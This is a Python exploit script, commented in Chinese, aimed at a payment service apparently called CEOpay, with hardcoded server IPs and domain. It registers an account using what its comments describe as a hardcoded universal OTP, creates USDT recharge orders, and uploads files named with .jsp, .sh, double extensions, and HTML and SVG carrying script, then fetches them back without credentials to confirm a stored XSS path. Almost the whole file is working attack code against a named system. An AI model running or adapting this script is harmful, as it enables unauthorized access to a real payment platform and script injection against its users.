#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Indus/CEOpay /app/usdt/orders/{uuid}/screenshot 后缀无白名单验证
   用法: python3 ceopay_screenshot_upload.py --host 43.204.115.142 --vhost web.ceopay.site
         --phone <自注册手机号> --png ./normal.png
   产出: 每个 filename 变体 新建一笔 usdt 订单 → 上传 → 零凭据回读，打印 落盘路径/后缀/回读状态
"""
import argparse, hashlib, http.client, json, uuid

PNG_1x1 = bytes.fromhex(
    '89504e470d0a1a0a0000000d49484452000000010000000108060000001f15c489'
    '0000000a49444154789c6360000002000100ffff03000006000557bfabd40000000049454e44ae426082')


class Ceo:
    def __init__(self, host, vhost, port=80):
        self.host, self.vhost, self.port = host, vhost, port
        self.token = None

    def _req(self, method, path, body=None, headers=None, timeout=25):
        h = {'Host': self.vhost}
        if self.token:
            h['Authorization'] = 'Bearer ' + self.token
        if headers:
            h.update(headers)
        c = http.client.HTTPConnection(self.host, self.port, timeout=timeout)
        c.request(method, path, body=body, headers=h)
        r = c.getresponse()
        data = r.read()
        ct = r.getheader('Content-Type')
        c.close()
        return r.status, data, ct

    # ① 零成本会话：注册接口的 code 就是该系硬编码万能 OTP
    def register(self, phone, username, password, invite='CEO2026', code='131415'):
        body = json.dumps({'phone': phone, 'username': username,
                           'password': password, 'inviteCode': invite, 'code': code})
        st, d, _ = self._req('POST', '/app/auth/register', body,
                             {'Content-Type': 'application/json'})
        j = json.loads(d)
        assert j.get('code') == 200, (st, d[:200])
        self.token = j['data']['accessToken']
        return j['data'].get('uuid')

    # ② 每个 filename 变体必须新建一笔订单（同单二次上传恒 code:2002）
    def new_order(self, amount='10'):
        st, d, _ = self._req('POST', '/app/usdt/recharge',
                             json.dumps({'usdtAmount': amount, 'txHash': ''}),
                             {'Content-Type': 'application/json'})
        j = json.loads(d)
        assert j.get('code') == 200, (st, d[:200])
        return j['data']['uuid']

    # ③ 上传：filename 完全由客户端决定
    def upload(self, order_uuid, filename, payload, ctype='image/png'):
        b = '----zz' + uuid.uuid4().hex
        body = (('--%s\r\n' % b).encode()
                + ('Content-Disposition: form-data; name="file"; filename="%s"\r\n' % filename).encode('utf-8')
                + ('Content-Type: %s\r\n\r\n' % ctype).encode()
                + payload + b'\r\n' + ('--%s--\r\n' % b).encode())
        st, d, _ = self._req('POST', '/app/usdt/orders/%s/screenshot' % order_uuid, body,
                             {'Content-Type': 'multipart/form-data; boundary=' + b,
                              'Content-Length': str(len(body))})
        if st != 200:
            return None, None, (st, d[:120])
        j = json.loads(d)
        return j.get('code'), (j.get('data') or {}).get('screenshot'), (st, d[:120])

    # ④ 零凭据回读：上传目录 == nginx /uploads 静态根
    def readback(self, stored_path):
        if not stored_path:
            return None
        p = '/' + stored_path.lstrip('/')
        old, self.token = self.token, None       # 故意不带 Authorization
        try:
            st, d, ct = self._req('GET', p)
        finally:
            self.token = old
        return st, len(d), ct, hashlib.md5(d).hexdigest()[:8]


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument('--host', required=True, help='源站 IP，如 43.204.115.142 或 35.154.115.247')
    ap.add_argument('--vhost', default='web.ceopay.site')
    ap.add_argument('--phone', required=True, help='未被占用的手机号')
    ap.add_argument('--username', default='zzkb' + str(uuid.uuid4().hex[:8]))
    ap.add_argument('--password', default='Zz!136250kb')
    ap.add_argument('--png', help='合法 PNG 文件（默认 1x1 内置）')
    args = ap.parse_args()

    png = open(args.png, 'rb').read() if args.png else PNG_1x1
    html = b"<html><body><script>document.title='KB-UPLOAD-PROOF'</script></body></html>"
    svg = b"<svg xmlns='http://www.w3.org/2000/svg'><script>alert(document.domain)</script></svg>"

    c = Ceo(args.host, args.vhost)
    c.register(args.phone, args.username, args.password)
    print('[+] registered, token len=%d' % len(c.token))

    # (filename, 内容, part Content-Type) ；后缀决定回读 Content-Type
    cases = [
        ('kb-base.png', png, 'image/png'),          # 阳性对照
        ('kb-probe.aaa', png, 'image/png'),         # 任意非图片后缀
        ('kb-probe.jsp', png, 'application/octet-stream'),
        ('kb-probe.sh', png, 'image/png'),
        ('kb-probe.jpg;.jsp', png, 'image/jpeg'),   # 分号/双后缀
        ('kb-probe.html', html, 'image/png'),       # 活动内容：回读应为 text/html
        ('kb-probe.svg', svg, 'image/png'),         # 活动内容：回读应为 image/svg+xml
    ]
    for fn, data, ct in cases:
        u = c.new_order()
        code, stored, raw = c.upload(u, fn, data, ct)
        rb = c.readback(stored)
        print('filename=%-20s upload=%-4s code=%-6s stored=%-52s readback=%s'
              % (fn, raw[0], code, stored, rb))
        if rb and rb[0] == 200 and rb[2] in ('text/html', 'image/svg+xml'):
            print('    [!] 活动内容同源回吐 —— 可升级为存储型 XSS：见 payload 后缀为 .html/.svg')


if __name__ == '__main__':
    main()